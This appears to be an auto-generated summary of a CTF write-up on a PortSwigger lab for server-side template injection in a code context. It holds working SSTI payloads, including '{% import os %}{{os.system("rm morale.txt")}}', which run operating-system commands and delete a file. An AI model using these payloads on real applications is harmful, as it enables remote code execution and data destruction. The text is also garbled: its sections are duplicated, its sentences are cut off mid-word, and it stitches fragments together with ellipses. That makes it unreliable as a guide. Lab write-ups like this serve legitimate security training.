# Basic server-side template injection (code context)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3FE5A2B27AA6168A`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/Server-Side-Template-Injection/SSTI-2/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Server-Side-Template-Injection/SSTI-2/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `command_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Basic server-side template injection (code context)! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Basic server-side template injection (code context)! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Basic server-side template injection (code context) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Exploitation (command 2)

## Tools

burpsuite, python, file

## Phases

### exploitation: Exploitation

Home page: First, let's detect is there any Server-Side Template Injection vulnerability. Post comment: Based on my experience, some comments functionality in a web page, it might be using some template engine to render users' comment. Let's try to fuzz that via Burp Suite! Nope. I don't think it's vulnerable to SSTI. Let's login as user wiener: In here, we can pick our preferred name. Let's try to submit it: When we clicked Submit button, it'll send a POST request to /my-account/change-blog-pos

```py
blog-post-author-display = getQueryParameter('blog-post-author-display')
engine.render("Hello {{"+blog-post-author-display+"}}", data)
```

**Expected:** {{trigger_error}}
...
{% import os %}{{os.system("cmd_here")}}
...
{% import os %}{{os.system("ls")}}
{% import os %}{{os.system("rm morale.txt")}}

### exploitation: Exploitation (command 2)

Home page: First, let's detect is there any Server-Side Template Injection vulnerability. Post comment: Based on my experience, some comments functionality in a web page, it might be using some template engine to render users' comment. Let's try to fuzz that via Burp Suite! Nope. I don't think it's vulnerable to SSTI. Let's login as user wiener: In here, we can pick our preferred name. Let's try to submit it: When we clicked Submit button, it'll send a POST request to /my-account/change-blog-pos

Documented artifact:
user.name}}-SSTI payload...{{7*7}}

**Expected:** {{trigger_error}}
...
{% import os %}{{os.system("cmd_here")}}
...
{% import os %}{{os.system("ls")}}
{% import os %}{{os.system("rm morale.txt")}}

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/Server-Side-Template-Injection/SSTI-2/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Server-Side-Template-Injection/SSTI-2/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
